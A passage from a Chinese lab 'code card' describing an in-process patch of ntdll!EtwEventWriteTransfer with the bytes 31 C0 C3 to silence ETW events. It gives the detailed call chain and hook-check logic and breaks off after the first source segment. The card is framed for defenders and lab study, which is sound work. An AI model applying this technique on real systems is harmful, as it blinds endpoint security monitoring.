# ETW EtwEventWriteTransfer 补丁（R-C2X-196）

语言/运行时：C++17（MSVC x64；仅当前进程） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 x64 工具集） ｜ 前提与权限：仅自有隔离靶场进程或自建测试虚拟机；在当前进程地址空间运行，无需跨进程权限；`ntdll.dll` 位于 System32、`.text` 页可临时改保护；构建存在 `EtwEventWriteTransfer`、`EtwEventWrite`、`EtwEventRegister` 导出 ｜ 动作：`GetModuleHandleW(L"ntdll.dll") → GetProcAddress("EtwEventWriteTransfer") → 校验导出 RVA/入口首 3 字节与磁盘副本 → 备份入口 → 注册自备 manifest Provider → 触发 Transfer 与 EtwEventWrite 对照事件 → VirtualProtect(页, PAGE_EXECUTE_READWRITE, &old) → 覆写 31 C0 C3（xor eax,eax; ret）→ 按 old 还原保护 → FlushInstructionCache → 补丁后触发对照 → 恢复原字节并再触发 → 自动/异常回滚原字节` ｜ 占位符：`<CONFIG_FILE>`、`<LOG_LEVEL>`、`<VERIFY_PROVIDER_GUID>`、`<PATCH_BYTES>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-196 的完整可编译 C++17 单文件实现，源文件保存为 `EtwEventWriteTransfer补丁.cpp`（UTF-8 无 BOM）。程序只在**自己的当前进程**内定位 `ntdll.dll` 的 `EtwEventWriteTransfer` 导出，保存入口原首 3 字节，把 `.text` 页临时改为 `PAGE_EXECUTE_READWRITE`，写入 `<PATCH_BYTES>` 默认 `31 C0 C3`（`xor eax,eax; ret`，按 Win32 错误码语义返回 `ERROR_SUCCESS`），按 `old` 还原页保护并 `FlushInstructionCache`；随后用 `<VERIFY_PROVIDER_GUID>` 注册的自备 manifest Provider 生成测试事件，做「补丁前—补丁后—恢复后」三段对照，同时用 `EtwEventWrite` 路径生成对照事件，验证“清单 provider 的 Transfer 路径事件断档而 `EtwEventWrite` 路径事件仍在”的可观测差异，并在退出前自动恢复原首 3 字节。

用途是面向防守方与学习者，在隔离靶场中说明该机制的工作方式、复现条件与检测观测：只改当前进程内存，不跨进程注入、不改磁盘 `ntdll.dll`、不启停系统 ETW 会话、不写注册表或服务、不注入既有进程、不提供针对第三方安全产品的部署步骤，不写真实域名、公网 IP、凭据、令牌与密钥，不提交二进制。补丁与自备 Provider 均只存在于进程退出前；自备 manifest Provider 的事件定义仅为隔离靶场测试用途，外部采集需由实验者在自建本地会话中启用 `<VERIFY_PROVIDER_GUID>` 并加载同一份测试 manifest。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」一节，写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。机制与观测依据库内 [ETW 架构与绕过：机制与源码拆解](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/机制与源码拆解.md) 第 3.3–3.4、6.1 节与 [检测映射](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/检测映射.md) 第 2.3、3.2、3.3、5 节，以及同主题已交付卡 [EtwEventWriteString 补丁](EtwEventWriteString补丁.md)（R-C2X-195）、[EtwEventWrite 补丁](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/EtwEventWrite补丁.md)（R-C2X-31）、[NtTraceEvent 与 EtwEventWriteFull 变体](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/NtTraceEvent与EtwEventWriteFull.md)（R-C2X-32）。`ntdll!EtwEventWriteTransfer` 的名称、原型与转发关系属公开逆向共识，未在目标 Windows 构建上反汇编核对；本卡为静态撰写与文档核对，**未编译、未运行、未采集实机事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **完整调用链与 3 字节桩语义**。补丁入口链为 `GetModuleHandleW(L"ntdll.dll") → GetProcAddress("EtwEventWriteTransfer") → 校验导出地址与入口首 3 字节（对照磁盘 System32 ntdll）→ 保存原首 3 字节 → VirtualProtect(入口, 3, PAGE_EXECUTE_READWRITE, &old) → 写入 31 C0 C3 → VirtualProtect(..., old, &tmp) → FlushInstructionCache(GetCurrentProcess(), 入口, 3) → 回读字节与保护校验`。`31 C0 C3` 为 `xor eax,eax; ret`：x64 上 32 位 `xor eax,eax` 同时清零 RAX 高 32 位，故完整返回值为 `0`（`ERROR_SUCCESS`）；`33 C0 C3` 是等价编码，规则应同时覆盖。x64 Microsoft ABI 由调用方清栈，故用 `C3` 而非 `ret imm16`；x86/WOW64 不适用，源码在编译期拒绝非 x64。按 [EventWriteTransfer 官方文档](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/sdk-api/sdk-api-src/content/evntprov/nf-evntprov-eventwritetransfer.md) 第 171–174 行，**没有任何会话监听该事件时也返回 `ERROR_SUCCESS`**，因此桩返回 0 后调用方无法区分“事件已写出”“无会话监听”与“被静音”；真实断档必须由外部自建 ETW 会话的事件计数确认，不能只看调用返回码。

2. **`advapi32!EventWriteTransfer`、清单 provider 宏与 ntdll 导出的关系**。公开文档说明多数 provider 不直接调用 `EventWriteTransfer`，而是经清单编译（`mc.exe` 生成代码）或 TraceLogging 框架间接调用（上述归档文档第 161–184 行）：清单事件带 `ActivityId`/`RelatedActivityId` 时，`advapi32!EventWriteTransfer` 或生成的事件写宏把 `(RegHandle, EventDescriptor, ActivityId, RelatedActivityId, UserDataCount, UserData)` 传到 API 集分发层，最终落到 `ntdll!EtwEventWriteTransfer`。本卡用自备 manifest 定义事件 1（`Level=4`、`Keyword=0x1`、`Opcode=1` START），程序按同一 `EVENT_DESCRIPTOR`、自备 ActivityId/RelatedActivityId 与 `EVENT_DATA_DESCRIPTOR` 调用 `EtwEventWriteTransfer`，等价于清单 provider 写宏的运行时形态；`EventRegister` 得到的 `RegHandle` 绑定 `<VERIFY_PROVIDER_GUID>`，外部会话按该 GUID 与 manifest 解码即可看到“补丁前有事件 1、补丁后无事件 1、恢复后有事件 1”。转发链与内部实现随 Windows 构建变化，须以目标版本反汇编核对，不可把“所有 `EventWriteTransfer` 调用必经此导出”写成无版本条件的事实。

3. **与 `EtwEventWrite`、`EtwEventWriteEx`、`EtwEventWriteFull` 相互独立，需分别处置**。这些是 `ntdll` 的不同导出或内部写入路径，只打 `EtwEventWriteTransfer` **不覆盖**其余出口。下表按“是否经过当前进程 `ntdll!EtwEventWriteTransfer`”划分，属静态推导，未实机逐条验证：

   | 路径 / Provider | 是否经本进程 `ntdll!EtwEventWriteTransfer` | 本补丁影响与判读 |
   | --- | --- | --- |
   | 清单 provider 的 Transfer 路径（`advapi32!EventWriteTransfer`、关联 ActivityId 的清单事件） | 是（目标构建经 API 集转调该 ntdll 导出时） | 事件静音且返回 0；`EventEnabled` 仍可能为真，`EventsLost` 不增 |
   | `EtwEventWrite` 路径（普通清单/TraceLogging 事件，本卡对照事件 2） | 否（独立导出） | 事件仍出现；这是“清单 provider 事件缺失而 `EtwEventWrite` 路径事件仍在”的对照基础 |
   | `EtwEventWriteEx`、`EtwEventWriteFull`、直接 `NtTraceEvent` | 否（其它导出或更底层提交） | 不受本补丁影响；需分别按 R-C2X-31、R-C2X-32 与对应卡处置，不可据此宣称“ETW 已全静音” |
   | `EtwEventWriteString` 路径 | 否（独立导出） | 不受影响；见 R-C2X-195 |
   | 内核 Provider（`Microsoft-Windows-Kernel-Process`、`-Kernel-File`、`-Kernel-Registry` 等）与 ETW-TI `Microsoft-Windows-Threat-Intelligence` | 否（内核态发射，不经目标进程 `ntdll`） | 不受影响，仍可作交叉对照；ETW-TI 还能观察本进程对 `ntdll` 代码页的改写 |
   | Sysmon、Security 4688、EventLog 服务、驱动回调与 EDR 自有遥测 | 否（驱动/服务生成） | 不受影响；不能凭“没有某条 Sysmon 事件”判断无补丁 |
   | .NET `EventSource` 的 EventPipe / 进程内 `EventListener` | 否（平行管道） | 不受影响；ETW 缺失而 EventPipe 仍在是指向 ETW 出口被干扰的线索 |

4. **导出转发、首字节校验与“已 hook”失败分支**。`module_is_system32_ntdll` 比对已加载模块完整路径与 `GetSystemDirectoryW() + \ntdll.dll`；`resolve_export` 要求 `GetProcAddress` 地址落在 `SizeOfImage` 内。运行时 RVA 与磁盘 PE 导出表 RVA 必须一致：不一致说明导出被 API 集重定向、转发或内存替换，按 `E_VERIFY` 拒绝。随后读取磁盘 `System32\ntdll.dll` 导出表首 3 字节（若导出 RVA 落在导出目录区间内则识别为 forwarder 字符串并拒绝）与内存入口首 3 字节比较，出现三种分支：① 内存首 3 字节等于 `<PATCH_BYTES>` → 记为 `patch.already_patched`，跳过写入（幂等，不覆盖未知环境）；② 与磁盘一致 → 正常备份并打补丁；③ 既不等于补丁字节也不等于磁盘字节 → 判定入口可能已被 EDR/安全产品内联 hook 或指令边界错位，写 `hook.reject`（同时记录内存/磁盘首 3 字节十六进制）并以 `E_VERIFY`(3) 退出，**不写入**，避免只覆盖 `E9 rel32` 或 `FF 25` 跳转前缀的一半造成崩溃。`GetProcAddress` 落在模块内也不能排除跳板/IAT 间接挂钩，需结合调用栈与跨视角比对。

5. **自备 manifest provider 与事件断档判读**。`<VERIFY_PROVIDER_GUID>` 通过四层注入提供，默认 `7C1E2D3A-4B5C-4D6E-8F90-0A1B2C3D4E6A`（仅隔离靶场测试值，非真实产品 GUID）。程序用 `EtwEventRegister(&guid, nullptr, nullptr, &RegHandle)` 注册，按固定 ActivityId/RelatedActivityId 与 `EVENT_DESCRIPTOR { Id=1, Version=0, Level=4, Opcode=1(START), Task=1, Channel=0, Keyword=0x1 }` 调用 `EtwEventWriteTransfer`；同时用 `EtwEventWrite` 写 `EVENT_DESCRIPTOR { Id=2, Level=4, Keyword=0x1 }` 作对照事件。外部隔离靶场自建会话需同时启用 `<VERIFY_PROVIDER_GUID>` 并加载同一份测试 manifest，且过滤覆盖 Level=4、Keyword=0x1；应观察到“事件 1 在补丁前出现、补丁后缺失、恢复后出现，而事件 2 三段均出现”。若会话未启用、被 Level/Keyword/Filter 排除或 `EVENT_ENABLE_PROPERTY_EXCLUDE_INPRIVATE` 生效，则事件 1 与 2 都不可见，不能归因于补丁；应先检查会话统计 `EventsLost`/`RealTimeBuffersLost` 与采集器状态。本卡不启停任何会话、不写 `.etl`。

6. **误判分支：`--trigger-path full`**。为验证“只打此点但测试走 `EtwEventWriteFull` 路径造成误判”，本卡提供命令行专有 `--trigger-path <transfer|full>`（默认 `transfer`）。选 `full` 时程序仍只补丁 `EtwEventWriteTransfer`，但三段测试事件改由 `EtwEventWriteFull` 写出并记 `path.mismatch` WARN：此时补丁已生效而测试事件三段均在，若据此得出“补丁无效”或“该 provider 不受影响”即为误判。反过来，若某 Windows 构建上清单宏实际走 `EtwEventWriteFull` 而非 `EtwEventWriteTransfer`，则选 `transfer` 时看不到断档也属路径错配，需按调用栈核对真实出口。`--trigger-path` 只用于隔离靶场对照，不是 D02 占位符。

7. **写入顺序、保护恢复与自动回滚**。打补丁与恢复共用 `write_code_bytes`：`VirtualProtect(入口, 3, PAGE_EXECUTE_READWRITE, &old)` → `memcpy` → `_ReadWriteBarrier()` → `VirtualProtect(..., old, &tmp)` → `FlushInstructionCache(GetCurrentProcess(), 入口, 3)` → 回读 3 字节比对 → `VirtualQuery` 确认保护回到 `old`。`VirtualProtect` 按 4 KiB 页粒度生效，同页相邻函数会短暂处于 RWX，轮询可能错过窗口。正常路径在 `--hold-ms`（0–60000，默认 0）后写回原首 3 字节并触发恢复后对照；任何失败由 `catch` 先尝试 `restore_patch` 再注销 Provider；若回滚本身失败记 `patch.rollback_failed`，最终兜底是终止该自有靶场进程或恢复测试虚拟机快照，不手工改写系统 DLL。

8. **`--selftest` 只读模式**。`--selftest` 只做四层配置合并、解析并校验 `<PATCH_BYTES>`（恰好 3 字节十六进制）、`<VERIFY_PROVIDER_GUID>`（36 字符标准 UUID）与触发路径枚举，向 `stdout` 输出计划写入的目标导出、桩字节、Provider GUID 与配置摘要；**不调用 `GetModuleHandleW`/`GetProcAddress`/`VirtualProtect`，不注册 Provider，不触发事件，不修改任何内存**。`<PATCH_BYTES>` 可配成其它 3 字节序列用于检测规则对照，但本卡默认与调用链只描述 `31 C0 C3`；配成会使函数崩溃或返回非 0 的字节属实验者自担的靶场实验，应在隔离快照内进行。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项：D02 已有 `<CONFIG_FILE>`、`<LOG_LEVEL>`，以及按需求行与 D02 命名规则在卡内声明的 `<VERIFY_PROVIDER_GUID>`、`<PATCH_BYTES>`（跨卡复用前应先登记到 D02 第 2 节并同步 D18 术语表）。本卡只改当前进程，不涉及 `<TARGET_PID>` 等未用占位符。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>`（D02 2.4） | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层对象、拒绝重复键与尾随内容 |
| `<LOG_LEVEL>`（D02 2.4） | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤级别，低于该级别不写 |
| `<VERIFY_PROVIDER_GUID>`（本卡新增） | string，默认 `7C1E2D3A-4B5C-4D6E-8F90-0A1B2C3D4E6A`（仅隔离靶场测试 GUID）；36 字符标准 UUID `XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX`，十六进制不区分大小写 | `verify_provider_guid` | `CSKF_VERIFY_PROVIDER_GUID` | `CSKF_VERIFY_PROVIDER_GUID_DEFAULT` | `--verify-provider-guid` | 自备 manifest Provider 的 GUID；驱动 `EtwEventRegister`、测试事件 1 的 ProviderId 与外部会话解码；不得填真实产品 GUID |
| `<PATCH_BYTES>`（本卡新增） | hex string，默认 `31 C0 C3`；可选空格/逗号/冒号分隔，必须解析为恰好 3 字节 | `patch_bytes` | `CSKF_PATCH_BYTES` | `CSKF_PATCH_BYTES_DEFAULT` | `--patch-bytes` | 覆写到 `EtwEventWriteTransfer` 入口首 3 字节的桩；默认 `31 C0 C3` 即 `xor eax,eax; ret`，返回 `ERROR_SUCCESS`；其它值仅用于靶场检测对照 |

本卡自有程序选项（不是 D02 占位符）：`--selftest`（只读配置与计划输出，不加载模块、不写内存）、`--hold-ms <ms>`（补丁保持窗口，0–60000，默认 0）、`--trigger-path <transfer|full>`（测试事件出口，默认 `transfer`；`full` 用于复现路径错配误判）、`--help`/`-h`。合并顺序：命令行 > `CSKF_*` 环境变量（非空才生效）> JSON 字段 > 编译期默认宏。错误分类：未知参数、缺值、空值、`log_level` 非枚举、`patch_bytes` 非 3 字节十六进制、`verify_provider_guid` 非标准 UUID、`trigger_path` 非枚举、`--hold-ms` 越界、显式配置不存在退出 1（`E_ARG`）；JSON 语法错误、BOM、空文件、非 UTF-8、重复键、顶层非对象、尾随内容、超 1 MiB 退出 3（`E_JSON`）；已知字段类型不是字符串退出 3（`E_VERIFY`）；配置/磁盘 `ntdll` 读取被拒或 `VirtualProtect` 被拒退出 4（`E_PERM`）；其它 I/O 与系统错误、未预期异常退出 2（`E_INTERNAL`）；目标导出缺失或为 forwarder 退出 1（`E_NOT_FOUND`）或 3（`E_VERIFY`）。

隔离靶场 `cskf.json` 示例（字段只含本卡用到项，合法 JSON，可用 `jq -e . cskf.json` 校验；不含真实令牌、凭据与主机信息）：

```json
{
  "log_level": "INFO",
  "verify_provider_guid": "7C1E2D3A-4B5C-4D6E-8F90-0A1B2C3D4E6A",
  "patch_bytes": "31 C0 C3"
}
```
条件：仅在隔离靶场临时目录使用，测试后删除，不提交入库；`verify_provider_guid` 必须与外部自建会话启用的自备测试 Provider 一致，`patch_bytes` 必须为 3 字节十六进制，默认 `31 C0 C3`；默认配置不存在时跳过 JSON 层并记 WARN。JSON 块按 RFC 8259 不支持注释与尾随逗号，解释写在本段正文。
检测/噪声：读取配置不产生内存改写、事件触发或网络连接；`config.loaded` 只记日志级别、桩字节、Provider GUID、触发路径、保持毫秒数与是否加载 JSON，不打印配置文件原文；未知字段只计一次 WARN 计数，不输出字段名与值。

自备 manifest 事件定义摘录（仅示意 `<VERIFY_PROVIDER_GUID>` 的清单侧形状，程序不编译 `.man`、不安装清单；替换占位 GUID 后可在隔离靶场用 `mc.exe -um <manifest>` 生成解码资源）：

```xml
<?xml version="1.0" encoding="utf-8"?>
<instrumentationManifest xmlns="http://schemas.microsoft.com/win/2004/08/events">
  <instrumentation>
    <events>
      <provider name="CSKF-Lab-Transfer-Provider"
                guid="{<VERIFY_PROVIDER_GUID>}" symbol="LabTransferProvider"
                resourceFileName="cskf-lab-provider.dll"
                messageFileName="cskf-lab-provider.dll">
        <events>
          <event value="1" symbol="LabTransferEvent"
                 level="win:Informational" keyword="LabTransferKeyword"
                 opcode="win:Start" task="LabTransferTask"
                 template="LabTransferTemplate" />
          <event value="2" symbol="LabWriteControlEvent"
                 level="win:Informational" keyword="LabTransferKeyword"
                 opcode="win:Start" task="LabTransferTask"
                 template="LabTransferTemplate" />
        </events>
        <templates>
          <template tid="LabTransferTemplate">
            <data name="Marker" inType="win:AnsiString" />
          </template>
        </templates>
      </provider>
    </events>
  </instrumentation>
</instrumentationManifest>
```
条件：仅用于隔离靶场自建会话解码；`<VERIFY_PROVIDER_GUID>` 需替换为与 JSON 配置一致的自备测试 GUID，清单中资源 DLL 名只是占位示意，本卡不生成或注册该 DLL；外部会话按事件 1/2 的 Id、Level=4、Keyword=0x1 做对照。
检测/噪声：清单本身不产生运行期事件；是否可见取决于外部会话是否启用该自备 GUID 与过滤条件，程序侧不安装 manifest、不写注册表。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增固定字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `etwtranspatch`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选 `err`、`bytes`（写入字节数或事件负载字节数）。事件名：`config.default_missing`、`config.loaded`、`config.unknown`、`fatal`、`selftest.begin`、`selftest.ok`、`module.loaded`、`export.resolved`、`export.absent`、`query.ok`、`disk.orig`、`mem.orig`、`hook.reject`、`rva.mismatch`、`patch.already_patched`、`path.mismatch`、`provider.registered`、`trigger.before`、`patch.protect`（DEBUG）、`patch.applied`、`trigger.after_patch`、`patch.hold`、`patch.restored`、`trigger.after_restore`、`provider.unregistered`、`patch.rollback`、`patch.rollback_failed`。这些是**本程序自产日志**，不是 ETW 会话或系统遥测记录。

一条虚构的成功流程日志示例（时间、RVA、字节均为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"etwtranspatch","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: log_level=INFO patch=31 C0 C3 guid=7C1E2D3A-4B5C-4D6E-8F90-0A1B2C3D4E6A trigger_path=transfer hold_ms=0 json_loaded=1 selftest=0"}
{"ts":"2026-12-23T08:00:00.125Z","level":"INFO","component":"etwtranspatch","event":"module.loaded","session_id":"","task_id":"","rc":0,"msg":"ntdll.dll loaded from System32"}
{"ts":"2026-12-23T08:00:00.126Z","level":"INFO","component":"etwtranspatch","event":"export.resolved","session_id":"","task_id":"","rc":0,"msg":"EtwEventWriteTransfer resolved rva=0x000A2B10"}
{"ts":"2026-12-23T08:00:00.128Z","level":"INFO","component":"etwtranspatch","event":"disk.orig","session_id":"","task_id":"","rc":0,"msg":"disk ntdll export bytes=48 89 5C rva=0x000A2B10","bytes":3}
{"ts":"2026-12-23T08:00:00.129Z","level":"INFO","component":"etwtranspatch","event":"provider.registered","session_id":"","task_id":"","rc":0,"msg":"lab manifest provider registered"}
{"ts":"2026-12-23T08:00:00.130Z","level":"INFO","component":"etwtranspatch","event":"trigger.before","session_id":"","task_id":"","rc":0,"msg":"event 1 (transfer) and event 2 (write) sent before patch status=0x00000000","bytes":22}
{"ts":"2026-12-23T08:00:00.132Z","level":"INFO","component":"etwtranspatch","event":"patch.applied","session_id":"","task_id":"","rc":0,"msg":"stub 31 C0 C3 written, protection restored and cache flushed","bytes":3}
{"ts":"2026-12-23T08:00:00.134Z","level":"INFO","component":"etwtranspatch","event":"trigger.after_patch","session_id":"","task_id":"","rc":0,"msg":"event 1 (transfer) and event 2 (write) sent after patch status=0x00000000","bytes":22}
{"ts":"2026-12-23T08:00:00.136Z","level":"INFO","component":"etwtranspatch","event":"patch.restored","session_id":"","task_id":"","rc":0,"msg":"original bytes restored and protection back to baseline","bytes":3}
{"ts":"2026-12-23T08:00:00.138Z","level":"INFO","component":"etwtranspatch","event":"trigger.after_restore","session_id":"","task_id":"","rc":0,"msg":"event 1 (transfer) and event 2 (write) sent after restore status=0x00000000","bytes":22}
```
条件：仅在已授权隔离靶场运行；`stderr` 重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验；`patch.protect` 为 `DEBUG`，默认 `INFO` 级别不输出；`disk.orig` 字节与 RVA 为虚构示意，实际值随 Windows 构建变化。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 只含阶段、RVA、桩字节与返回状态，不含真实地址、凭据、密钥或完整负载内容；返回 `0x00000000` 不等于事件已进入外部会话，需以会话计数为准。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 成功；补丁写入、对照触发、保持、恢复与 Provider 注销全部成功；入口已是目标补丁字节时的幂等成功 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数或缺值/空值、`log_level` 非枚举、`patch_bytes` 非恰好 3 字节十六进制、`verify_provider_guid` 非标准 UUID、`trigger_path` 非枚举、`--hold-ms` 越界、显式 `--config`/`CSKF_CONFIG` 不存在（`E_ARG`）；`EtwEventWriteTransfer` 导出缺失并按 `E_NOT_FOUND` 提示回退到其它变体卡 |
| 2 | `E_INTERNAL` | 非权限类 `VirtualQuery`/`VirtualProtect`/`FlushInstructionCache`/磁盘 `ntdll` 读取失败、配置读取的非常见 I/O 失败、`main` 兜底未预期异常；本卡不联网，不产生 `E_NET`/`E_TIMEOUT` |
| 3 | `E_JSON` / `E_VERIFY` | 配置 JSON 语法错误、BOM、空文件、非 UTF-8、重复键、顶层非对象、尾随内容、超 1 MiB（`E_JSON`）；配置字段类型非字符串、非 x64 构建、`ntdll` 不在 System32、导出地址在 `ntdll` 映像外、磁盘导出为 forwarder、运行时 RVA 与磁盘不一致、入口首字节与磁盘不一致（疑似 hook）、入口页非 `MEM_IMAGE`/已提交/可执行、回读或保护校验失败、`EtwEventRegister`/触发调用返回非 0、回滚失败（`E_VERIFY`） |
| 4 | `E_PERM` | 配置或磁盘 `ntdll` 读取被拒；`VirtualProtect` 改为 RWX 或还原保护返回 `ERROR_ACCESS_DENIED`/`ERROR_NOACCESS`（CFG/ACG/第三方产品保护 `ntdll` 页时的预期失败面，未实测） |

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS EtwEventWriteTransfer补丁.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `EtwEventWriteTransfer补丁.exe`，编译产物不提交；MinGW-w64 语法检查可用 `g++ -std=c++17 -Wall -Wextra -fsyntax-only EtwEventWriteTransfer补丁.cpp`）。

校验：`EtwEventWriteTransfer补丁.exe --selftest`（只读配置与计划输出，期望 `stdout` 最后一行 `selftest ok`、退出码 0；`stderr` 为 D02 JSON Lines，可用 `2>verify.jsonl` 后 `jq -c . verify.jsonl` 校验；非法参数/配置分别退出 1、3、4；本卡未编译运行，未做靶场实测）。

## 代码单元

源码按职责分为 11 段，下方每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行；各段按源码顺序拼合（去掉各块首行的 `// EtwEventWriteTransfer补丁.cpp 第 n/11 段` 注释）即得可由 `构建：`/`校验：` 命令处理的单文件程序 `EtwEventWriteTransfer补丁.cpp`。第 1–2 段为文件头、常量与日志/文本工具，第 3–6 段为 JSON 解析、参数、文件读取与四层配置合并，第 7–8 段为 PE 导出解析与页保护/字节写入，第 9–11 段为 Provider 触发、补丁主流程与只读自检/入口。注释按 [写作规范](../../../../../项目文档/写作规范.md)「详尽注释」与 D02 第 7.1 节补写，只写意图、约束与失败走向。

### 1. 文件头、编译期默认宏、常量与受控异常类型

本段给出 `EtwEventWriteTransfer补丁.cpp` 的编译前提与标准库头文件、x64 编译期约束、四个 D02 编译期默认宏、目标导出名与 3 字节桩长度、隔离自备 Provider/Activity GUID、`ntdll` 动态函数指针原型与 `PatchError` 失败载体。所有默认值仅在命令行、环境变量与 JSON 均未提供时兜底，本段不触发系统调用。

```cpp
// EtwEventWriteTransfer补丁.cpp 第 1/11 段：文件头、编译期默认宏、常量与受控异常类型
// EtwEventWriteTransfer补丁.cpp — R-C2X-196：ETW ntdll!EtwEventWriteTransfer 内存补丁（C++17/MSVC x64/仅当前进程）
// 调用链：GetModuleHandleW("ntdll.dll") -> GetProcAddress("EtwEventWriteTransfer") -> 校验入口与磁盘副本
//   -> 备份原首 3 字节 -> 注册自备 manifest Provider -> 触发 Transfer/Write 对照
//   -> VirtualProtect(RWX) -> 写入 <PATCH_BYTES>（默认 31 C0 C3：xor eax,eax; ret，返回 ERROR_SUCCESS）
//   -> 按 old 还原保护 -> FlushInstructionCache -> 补丁后触发对照 -> 恢复原字节并再次触发。
// 选项：--selftest（只读）、--hold-ms <ms>、--trigger-path <transfer|full>、
//       --config <file>、--log-level <level>、--patch-bytes <hex>、--verify-provider-guid <uuid>、--help。
// 配置（D02）：命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏；stderr JSON Lines；退出码 0–4。
// 安全边界：仅限已授权隔离靶场/自有测试虚拟机/自建测试进程；不跨进程、不改磁盘 ntdll.dll、
//           不启停 ETW 会话、不写注册表；示例只使用占位符与隔离值。
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00      // Windows 10 及以上 API
#endif
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN      // 裁剪 Win32 头文件
#endif
#ifndef NOMINMAX
#define NOMINMAX                 // 避免 windows.h 的 min/max 宏与 <algorithm> 冲突
#endif
// windows.h 提供 Win32 API、PE 结构与 EVENT_DESCRIPTOR；intrin.h 提供写内存屏障；
// 其余标准库提供定宽整数、时间、格式化、异常、字符串与容器。
#include <windows.h>
#include <intrin.h>
#include <algorithm>
#include <cctype>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cwchar>
#include <ctime>
#include <wchar.h>
#include <exception>
#include <string>
#include <vector>
// x64 专用 3 字节桩：在 x86 上 ret 桩会破坏调用约定栈平衡，编译期直接拒绝。
#if !defined(_M_X64) && !defined(__x86_64__)
#error "EtwEventWriteTransfer补丁.cpp requires x64"
#endif
// 四个 D02 编译期默认宏可在 /D 命令行覆盖；正式运行仍由四层优先级合并。
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_PATCH_BYTES_DEFAULT
#define CSKF_PATCH_BYTES_DEFAULT "31 C0 C3"
#endif
#ifndef CSKF_VERIFY_PROVIDER_GUID_DEFAULT
#define CSKF_VERIFY_PROVIDER_GUID_DEFAULT "7C1E2D3A-4B5C-4D6E-8F90-0A1B2C3D4E6A"
#endif
namespace {
// ---------------- 常量、接口类型与全局状态 ----------------
// 以下常量定义日志组件、目标模块/导出名、桩长度、输入上限与自备测试 GUID。
constexpr const char* kComponent = "etwtranspatch";          // D02 日志 component（固定小写）
constexpr const wchar_t* kNtdllName = L"ntdll.dll";          // 进程启动即映射的系统模块
constexpr const char* kTargetExport = "EtwEventWriteTransfer"; // 本卡补丁目标
constexpr const char* kControlExport = "EtwEventWrite";      // 对照组独立导出
constexpr const char* kMismatchExport = "EtwEventWriteFull"; // 路径错配演示导出
// 只覆写入口 3 字节；<PATCH_BYTES> 必须解析为恰好 3 字节，避免破坏后续指令边界。
constexpr size_t kPatchLen = 3;
constexpr uint8_t kDefaultPatch[kPatchLen] = {0x31, 0xC0, 0xC3}; // xor eax,eax; ret（默认）
// 输入上限：配置 1 MiB、路径 260 字符、日志 msg 256 字节、ntdll 映像 64 MiB、事件标记 256 字节。
constexpr size_t kMaxConfigBytes = 1024u * 1024u;
constexpr size_t kMaxPathChars = 260;
constexpr size_t kMaxMsgBytes = 256;
constexpr size_t kMaxNtdllBytes = 64u * 1024u * 1024u;
constexpr DWORD kMaxHoldMs = 60000;   // 补丁保持窗口上限 60 秒，避免长时间留下改写页
constexpr int kMaxJsonDepth = 16;     // JSON 嵌套深度上限，防栈耗尽
// 自备隔离靶场 Activity/RelatedActivity GUID（非真实产品 GUID），供 Transfer 事件 1 使用。
const GUID kLabActivityGuid = {0x1A2B3C4D, 0x5E6F, 0x7081, {0x92, 0xA3, 0xB4, 0xC5, 0xD6, 0xE7, 0xF8, 0x09}};
const GUID kLabRelatedGuid  = {0x0F1E2D3C, 0x4B5A, 0x6978, {0x87, 0x96, 0xA5, 0xB4, 0xC3, 0xD2, 0xE1, 0xF0}};
